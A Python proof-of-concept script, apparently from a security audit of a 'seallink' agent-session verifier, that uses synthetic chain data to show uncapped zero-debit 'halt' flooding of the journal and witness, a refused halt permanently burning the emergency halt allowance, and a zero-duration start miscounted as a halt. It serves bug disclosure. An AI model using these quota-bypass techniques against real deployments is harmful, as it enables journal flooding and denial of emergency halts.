#!/usr/bin/env python3
"""
PoC for H-S5-02 (Class I — Confirmed Spec + Implementation Exploit, HIGH):
1. Unbounded zero-debit `agent/session(op="halt")` `session-use` journal & external CAS witness
   flooding via `verify_bearer_session` (which omits `zero_debit_halt_counts` completely!).
2. In `admit_and_reserve`: `commit_result(outcome="refused")` NEVER decrements
   `zero_debit_halt_counts`, permanently burning the emergency `halt` allowance on transient failure;
   and `op="start", max_wall_sec="0"` writes `amount="0"` on `seallink/duration` and is miscounted
   into `zero_debit_halt_counts` because `reservation` entries omit `op`.
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
from seallink_verifier import (
    ChainView,
    FencedJournal,
    Tier1Verifier,
    jsonschema_available,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-s5-02:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "owner_pol": {"kind": "key", "pk": pk33},
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
    }


def _h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5-02:{lbl}".encode("utf-8")).hex()


def main() -> int:
    assert jsonschema_available(), "jsonschema Draft 2020-12 MUST be enabled"
    ver = Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS,
        enforce_schemas=True,
        require_jsonschema=True,
        enabled_modules={"core", "bearer-sessions"},
    )

    k_host_own = _kp("host-own")
    k_host_gr = _kp("host-grant")
    k_host_rcpt = _kp("host-rcpt")
    k_ag = _kp("agent-rcpt")
    k_cseal = _kp("contract-seal")
    k_gseal = _kp("grant-seal")
    fund_k = _kp("fund")

    tip_h = 750000
    now = 1770000000
    blks = {_h32(f"blk-{h}"): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_txid = _h32("fund-tx")
    cseal_txid = _h32("cseal-tx")
    gseal_txid = _h32("gseal-tx")
    ganc_txid = _h32("ganc-tx")
    a_host_txid = _h32("assent-host-tx")
    a_ag_txid = _h32("assent-ag-tx")
    cfg_sha = _h32("agent-cfg")

    host_reg = {"txid": _h32("host-reg"), "vout": 0}
    host_pin = {"name": "id/station", "owner_policy": k_host_own["owner_pol"], "registration": host_reg}
    target = "station:id/station:slot1"

    # Contract binding config_sha256 + host & agent parties
    c_obj: dict[str, Any] = {
        "clause_commitments": [_h32("cl0")],
        "config_sha256": cfg_sha,
        "contract_salt": _h32("csalt"),
        "genesis": GENESIS,
        "network": "main",
        "parties": [
            {"name_pin": host_pin, "party_id": "host", "role": "station_host", "signing_policy": {"m": 1, "pks": [k_host_gr["xonly"]]}},
            {"party_id": "agent", "role": "agent", "signing_policy": {"m": 1, "pks": [k_ag["xonly"]]}},
        ],
        "profile": "seallink-agent-v1",
        "seal": {"script_policy": k_cseal["owner_pol"], "txid": cseal_txid, "vout": 0},
        "type": "seallink-contract/1",
        "window": {"not_after_height": tip_h + 2000, "not_before_height": tip_h - 100},
    }
    cid = sl.object_id(c_obj)
    assent_host = sl.sign_envelope(
        {
            "expires_at": now + 3600,
            "genesis": GENESIS,
            "issued_at": now - 7200,
            "network": "main",
            "nonce": _h32("n-host"),
            "party_id": "host",
            "party_name": "id/station",
            "party_role": "station_host",
            "target_id": cid,
            "target_type": "seallink-contract/1",
            "type": "seallink-assent/1",
        },
        [k_host_gr["sk"]],
    )
    assent_ag = sl.sign_envelope(
        {
            "expires_at": now + 3600,
            "genesis": GENESIS,
            "issued_at": now - 7200,
            "network": "main",
            "nonce": _h32("n-ag"),
            "party_id": "agent",
            "party_role": "agent",
            "target_id": cid,
            "target_type": "seallink-contract/1",
            "type": "seallink-assent/1",
        },
        [k_ag["sk"]],
    )

    # Grant with starts max="1" + duration max="3600"
    gp: dict[str, Any] = {
        "capabilities": [
            {
                "action": "agent/session",
                "quotas": [
                    {"kind": "seallink/count", "max": "1", "resource": target, "unit": "starts", "window": "term"},
                    {"kind": "seallink/duration", "max": "3600", "resource": target, "unit": "seconds", "window": "term"},
                ],
                "target": target,
                "where": {},
            }
        ],
        "contract_id": cid,
        "executor": {"key": k_host_rcpt["xonly"], "name": "id/station"},
        "genesis": GENESIS,
        "issuer": {**host_pin, "role_policy": {"m": 1, "pks": [k_host_gr["xonly"]]}},
        "network": "main",
        "not_after_height": tip_h + 1000,
        "not_before_height": tip_h - 5,
        "recent_block": _h32(f"blk-{tip_h - 10}"),
        "recipient": {"key": k_ag["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "kind": "revocable",
            "mode": "seal",
            "seal": {"script_policy": k_gseal["owner_pol"], "txid": gseal_txid, "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    g_env = sl.sign_envelope(gp, [k_host_gr["sk"]])
    gid = sl.object_id(gp)
    iss_commit = sl.signing_digest(
        {"contract_id": cid, "genesis": GENESIS, "grant_content_addr": sl.content_addr(g_env), "grant_id": gid, "type": "seallink-issuance/1"}
    ).hex()

    host_hist = make_name_history(
        "id/station",
        host_reg,
        k_host_own["owner_pol"],
        {"link": {"grant": k_host_gr["xonly"]}},
        first_height=tip_h - 2000,
        update_height=tip_h - 1000,
    )
    for u in host_hist["updates"]:
        u["block_hash"] = _h32(f"blk-{u['confirmed_height']}")
        u["block_time"] = btimes[str(u["confirmed_height"])]

    ch_dict = {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _h32(f"blk-{tip_h}"),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
            "end": {"height": tip_h, "hash": _h32(f"blk-{tip_h}")},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _h32(f"blk-{tip_h}"), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {"id/station": host_hist},
        "txs": {
            fund_txid: {
                "block_hash": _h32(f"blk-{tip_h - 2500}"),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "outputs": {"0": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000000}},
            },
            cseal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 20}"),
                "block_time": btimes[str(tip_h - 20)],
                "confirmed_height": tip_h - 20,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": k_cseal["spk"], "value_sat": 1000}},
            },
            gseal_txid: {
                "block_hash": _h32(f"blk-{tip_h - 8}"),
                "block_time": btimes[str(tip_h - 8)],
                "confirmed_height": tip_h - 8,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {
                    "0": {"script_pubkey_hex": k_gseal["spk"], "value_sat": 1000},
                    "1": {"script_pubkey_hex": fund_k["spk"], "value_sat": 1000},
                },
            },
            ganc_txid: {
                "block_hash": _h32(f"blk-{tip_h - 6}"),
                "block_time": btimes[str(tip_h - 6)],
                "confirmed_height": tip_h - 6,
                "inputs": [make_segwit_input(gseal_txid, 1, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, iss_commit).hex(), "value_sat": 0}},
            },
            a_host_txid: {
                "block_hash": _h32(f"blk-{tip_h - 10}"),
                "block_time": btimes[str(tip_h - 10)],
                "confirmed_height": tip_h - 10,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_host)).hex(), "value_sat": 0}},
            },
            a_ag_txid: {
                "block_hash": _h32(f"blk-{tip_h - 10}"),
                "block_time": btimes[str(tip_h - 10)],
                "confirmed_height": tip_h - 10,
                "inputs": [make_segwit_input(fund_txid, 0, witness_extra=[fund_k["pk33"]], prevout_script_pubkey_hex=fund_k["spk"])],
                "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_ag)).hex(), "value_sat": 0}},
            },
        },
    }
    ch = ChainView(ch_dict)
    ecfg = {
        "name": "id/station",
        "key": k_host_rcpt["xonly"],
        "pin": host_pin,
        "runtime_config_sha256": cfg_sha,
    }
    bundle = {
        "assent_anchors": {"agent": a_ag_txid, "host": a_host_txid},
        "contract": c_obj,
        "contract_assents": [assent_host, assent_ag],
        "grants": [g_env],
    }

    # --- EXPLOIT A: Unbounded zero-debit op="halt" flooding in verify_bearer_session ---
    cas_a: dict[str, Any] = {}
    j_a = FencedJournal(_h32("j-a"), external_witness=cas_a, chain_scope=("main", GENESIS))
    open_p = {
        "executor": {"key": k_host_rcpt["xonly"], "name": "id/station"},
        "exp": now + 600,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "a" * 64,
        "op": "open",
        "proof_path": [{"grant_id": gid, "issuance_txid": ganc_txid}],
        "quotas": [
            {"kind": "seallink/count", "max": "1", "resource": target, "unit": "starts", "window": "term"},
            {"kind": "seallink/duration", "max": "3600", "resource": target, "unit": "seconds", "window": "term"},
        ],
        "slot_binding": _h32("slot-bind"),
        "type": "seallink-session-open/1",
    }
    r_open = ver.verify_session_open(sl.sign_envelope(open_p, [k_ag["sk"]]), bundle, ch, j_a, ecfg)
    assert r_open.verdict == "ADMIT", f"session open failed: {r_open}"
    tok = r_open.details["bearer_token"]
    pos_before = j_a.pos
    assert cas_a["pos"] == pos_before

    # Grant has starts max="1" -> FORK #4 cap should be max(1, 1) = 1.
    # Yet verify_bearer_session admits 25 consecutive zero-debit halts, writing 25 session-use entries!
    flood_n = 25
    for i in range(flood_n):
        r_bs = ver.verify_bearer_session(
            tok,
            _h32("slot-bind"),
            ch,
            j_a,
            grant_env=g_env,
            contract_env=c_obj,
            action="agent/session",
            target=target,
            arguments={"config_sha256": cfg_sha, "op": "halt", "session_slot": "s1"},
            executor_cfg=ecfg,
        )
        assert r_bs.verdict == "ADMIT", f"bearer halt #{i+1} unexpectedly failed: {r_bs}"
    assert j_a.pos == pos_before + flood_n, f"Expected +{flood_n} journal entries, got {j_a.pos - pos_before}"
    assert cas_a["pos"] == pos_before + flood_n, "External CAS witness advanced unboundedly!"

    # --- EXPLOIT B1: Refused op="halt" permanently burns zero_debit_halt_counts in admit_and_reserve ---
    j_b1 = FencedJournal(_h32("j-b1"), chain_scope=("main", GENESIS))
    inv_halt1_p = {
        "action": "agent/session",
        "arguments": {"config_sha256": cfg_sha, "op": "halt", "session_slot": "s1"},
        "executor": {"key": k_host_rcpt["xonly"], "name": "id/station"},
        "exp": now + 300,
        "genesis": GENESIS,
        "iat": now - 10,
        "network": "main",
        "nonce": "b" * 64,
        "proof_path": [{"grant_id": gid, "issuance_txid": ganc_txid}],
        "target": target,
        "type": "seallink-invocation/1",
    }
    inv_halt1 = sl.sign_envelope(inv_halt1_p, [k_ag["sk"]])
    r_h1 = ver.admit_and_reserve(inv_halt1, bundle, ch, j_b1, ecfg)
    assert r_h1.verdict == "ADMIT", f"1st halt failed: {r_h1}"
    # Settle 1st halt as outcome="refused" (transient refusal!)
    rcpt_ref = sl.sign_envelope(
        {
            "action": "agent/session",
            "executor_name": "id/station",
            "genesis": GENESIS,
            "grant_id": gid,
            "invocation_id": sl.object_id(inv_halt1_p),
            "network": "main",
            "outcome": "refused",
            "recorded_at": now,
            "refusal_code": "CHAIN_UNHEALTHY",
            "settlements": [
                {"account": "own", "kind": "seallink/count", "released": "0", "reserved": "0", "resource": target, "settled": "0", "unit": "starts", "window": "term"},
                {"account": "own", "kind": "seallink/duration", "released": "0", "reserved": "0", "resource": target, "settled": "0", "unit": "seconds", "window": "term"},
            ],
            "tip_hash": _h32(f"blk-{tip_h}"),
            "tip_height": tip_h,
            "type": "seallink-receipt/1",
        },
        [k_host_rcpt["sk"]],
    )
    r_cm = ver.commit_result(rcpt_ref, j_b1, ecfg, invocation_id=sl.object_id(inv_halt1_p), grant_id=gid)
    assert r_cm.verdict == "ADMIT", f"commit_result(refused) failed: {r_cm}"
    # Retry halt with fresh nonce -> permanently refused QUOTA_EXCEEDED even though 0 halts executed!
    inv_halt2_p = {**inv_halt1_p, "nonce": "c" * 64}
    r_h2 = ver.admit_and_reserve(sl.sign_envelope(inv_halt2_p, [k_ag["sk"]]), bundle, ch, j_b1, ecfg)
    assert r_h2.verdict == "REFUSE" and r_h2.refusal_code == "QUOTA_EXCEEDED", f"Expected refused halt retry lockout, got {r_h2}"

    # --- EXPLOIT B2: op="start" with max_wall_sec="0" is miscounted into zero_debit_halt_counts ---
    j_b2 = FencedJournal(_h32("j-b2"), chain_scope=("main", GENESIS))
    inv_start0_p = {
        **inv_halt1_p,
        "arguments": {"config_sha256": cfg_sha, "max_wall_sec": "0", "op": "start", "session_slot": "s1"},
        "nonce": "d" * 64,
    }
    r_s0 = ver.admit_and_reserve(sl.sign_envelope(inv_start0_p, [k_ag["sk"]]), bundle, ch, j_b2, ecfg)
    assert r_s0.verdict == "ADMIT", f"start with max_wall_sec=0 failed: {r_s0}"
    dur_bkey = (f"own:{gid}", ("seallink/duration", target, "seconds", "term"), "term")
    assert j_b2.zero_debit_halt_counts.get(dur_bkey, 0) == 1, (
        f"Expected op=start max_wall_sec=0 to mis-increment zero_debit_halt_counts, got {j_b2.zero_debit_halt_counts}"
    )

    # --- NEGATIVE CONTROL: admit_and_reserve DOES enforce cap=1 on direct op="halt" reservations ---
    j_nc = FencedJournal(_h32("j-nc"), chain_scope=("main", GENESIS))
    assert ver.admit_and_reserve(sl.sign_envelope({**inv_halt1_p, "nonce": "e" * 64}, [k_ag["sk"]]), bundle, ch, j_nc, ecfg).verdict == "ADMIT"
    pos_nc = j_nc.pos
    r_nc2 = ver.admit_and_reserve(sl.sign_envelope({**inv_halt1_p, "nonce": "f" * 64}, [k_ag["sk"]]), bundle, ch, j_nc, ecfg)
    assert r_nc2.verdict == "REFUSE" and r_nc2.refusal_code == "QUOTA_EXCEEDED" and j_nc.pos == pos_nc

    print("PASS H-S5-02 (Class I, HIGH): verify_bearer_session floods +25 zero-debit op=halt session-use entries uncapped; refused halt permanently burns allowance; op=start max_wall_sec=0 miscounted as halt.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
